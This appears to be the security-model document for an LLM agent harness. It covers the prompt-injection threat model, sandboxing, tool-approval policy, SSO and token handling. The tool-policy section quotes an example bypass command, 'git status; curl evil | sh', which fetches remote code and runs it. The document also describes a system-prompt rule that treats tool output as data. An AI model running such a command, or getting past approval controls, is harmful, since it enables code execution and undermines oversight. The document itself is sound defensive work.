# Security model

## Threat model

The harness has to stay safe when:

1. **The model is adversarial.** Prompt injection through a file, web page or
   command output can make the model ask for *anything*. Every tool input is
   treated as attacker-controlled.
2. **Users are mutually untrusted.** Operators must not be able to see or
   affect each other's sessions, approvals, keys or budgets.
3. **Credentials leak.** Tokens show up in logs, shell history and screenshots.
4. **Replicas fail mid-run.**

Out of scope for v1: a malicious administrator, a compromised identity
provider, and kernel escapes from a container. Use `sandbox.runtime: runsc`
(gVisor) or a microVM executor if that last one matters to you.

## Controls

### Execution isolation
* The Docker sandbox runs each command in a fresh container with
  `--network none`, `--read-only`, `--cap-drop ALL`,
  `--security-opt no-new-privileges`, pid, memory and CPU limits, a nofile
  ulimit, a non-root UID, and only the session workspace mounted. A `noexec`
  tmpfs is mounted for `/tmp`.
* No server environment variables reach tools. Both executors pass an explicit
  minimal environment, and `TestLocalScrubsEnv` checks this.
* A timeout kills the container itself (`docker rm -f`), not just the CLI.
* `sandbox.mode: local` gives **no isolation** and logs a warning at startup.
  Use it for development only.
* Give the server access to Docker through a socket proxy that allows only the
  container APIs (see `deploy/docker-compose.yaml`) or a rootless daemon.
  Access to the raw Docker socket is equivalent to root.

### File access
* All file tools go through `os.Root`, which the OS enforces: `..`, absolute
  paths and symlinks pointing outside the workspace fail. The tests cover all
  three, plus writes through symlinks.
* Read and write size caps apply. Search uses RE2, which runs in linear time,
  so there's no ReDoS.

### Network egress
* `http_fetch` is off by default. When it's enabled, it works only from an
  explicit host allowlist, and every connection is checked *at dial time*
  against loopback, RFC 1918, link-local (cloud metadata), CGNAT, ULA, NAT64
  and similar ranges, which defeats DNS rebinding. Redirects are re-checked,
  credentials in URLs are rejected, and environment proxies are ignored
  because they would bypass the IP check.

### Tool policy and approvals
* The policy is ordered allow/ask/deny rules, scoped by tool, argument regex
  and role, with built-in deny tripwires evaluated first.
* An allow rule that matches a `bash` pattern **doesn't apply** if the command
  contains shell control operators (`; & | \` $( > <` or a newline). This
  closes the classic bypass where `allow: git status*` would approve
  `git status; curl evil | sh`.
* A session's `auto_approve` can only turn `ask` into `allow`. It can never
  override `deny`.
* Approvals are durable rows that can be decided exactly once
  (compare-and-set), can only be decided by the session owner or an admin, and
  are audited. An approval that times out counts as a denial.
* The default system prompt tells the model that tool output is data, not
  instructions. This is defense in depth only; the controls above don't depend
  on the model following it.

### Identity and access
* **SSO:** OIDC authorization-code flow with PKCE (S256), a nonce, and
  single-use server-side state with a 10-minute expiry. The ID token's
  signature, issuer, audience and expiry are checked by `go-oidc`. Unverified
  emails are rejected. `allowed_domains` can restrict sign-ins by domain.
* **Account binding:** the first login binds an account to the IdP's
  (issuer, subject) pair. A different IdP identity that claims the same email
  is refused, which blocks cross-IdP takeover.
* **Role mapping:** roles come from IdP groups, the most privileged mapping
  wins, and they're re-synced at every login. `default_role: ""` denies users
  with no mapped group.
* **CLI login:** the CLI uses an RFC 8252 loopback redirect. Only a one-time
  login code valid for 2 minutes travels in the URL, and the CLI exchanges it
  over a POST. Session tokens never appear in URLs or browser history.
* **Tokens:** 256-bit random values with an identifiable prefix (`olh_k_` /
  `olh_s_`) so secret scanners can spot them. Only the SHA-256 hash is stored.
  API keys expire (90 days by default, 365 at most). Disabling a user or
  changing their role revokes all of their tokens immediately.
* **RBAC:** permissions are checked for every route. A resource owned by
  someone else returns **404, not 403**, so its existence doesn't leak. Admins
  can't change their own role or disable themselves.

### API hardening
* Strict JSON decoding (unknown fields are rejected), a body size limit, and
  bounds on every user-supplied list and string.
* Security headers on every response: nosniff, `X-Frame-Options: DENY`, a
  restrictive CSP, `Cache-Control: no-store`, and HSTS when serving over TLS.
* Server timeouts are set (ReadHeader, Read, Write and Idle) to resist
  slowloris attacks. SSE lifts the write deadline only for its own response.
* Logs contain the path only: no query strings (which carry OIDC codes), no
  headers (which carry tokens), and no prompts. Provider errors never include
  request headers.
* Every query is parameterized. No SQL is ever built from input.

### Secrets handling
* Config files hold no secrets. `*_env` fields name environment variables, and
  `${VAR}` expansion works only in the database DSN.
* The provider registry fails at startup if a referenced environment variable
  is empty.
* The CLI stores its token at `~/.config/llm-open-harness/credentials.json`
  with mode `0600`, and refuses non-HTTPS servers except on localhost.

### Audit
Logins (including failures), API key create and revoke, session
create/run/cancel/delete, approval decisions, policy denials and user changes
all go to `audit_log` with actor, target, IP and timestamp.

## Known limitations / roadmap
* The rate limiter is in-memory, so its limits apply per replica. A Redis-backed
  limiter is needed for globally exact limits.
* SQLite is for a single node. Use Postgres or MySQL for multiple replicas.
* MySQL ignores inline `REFERENCES`. The store deletes child rows explicitly
  when a session is deleted.
* Workspace contents and tool output are stored unencrypted. Use encrypted
  volumes and database encryption at rest.
* There's no per-tool network egress inside the sandbox. `network: bridge` is
  all-or-nothing, so put an egress proxy in front of it if you need one.
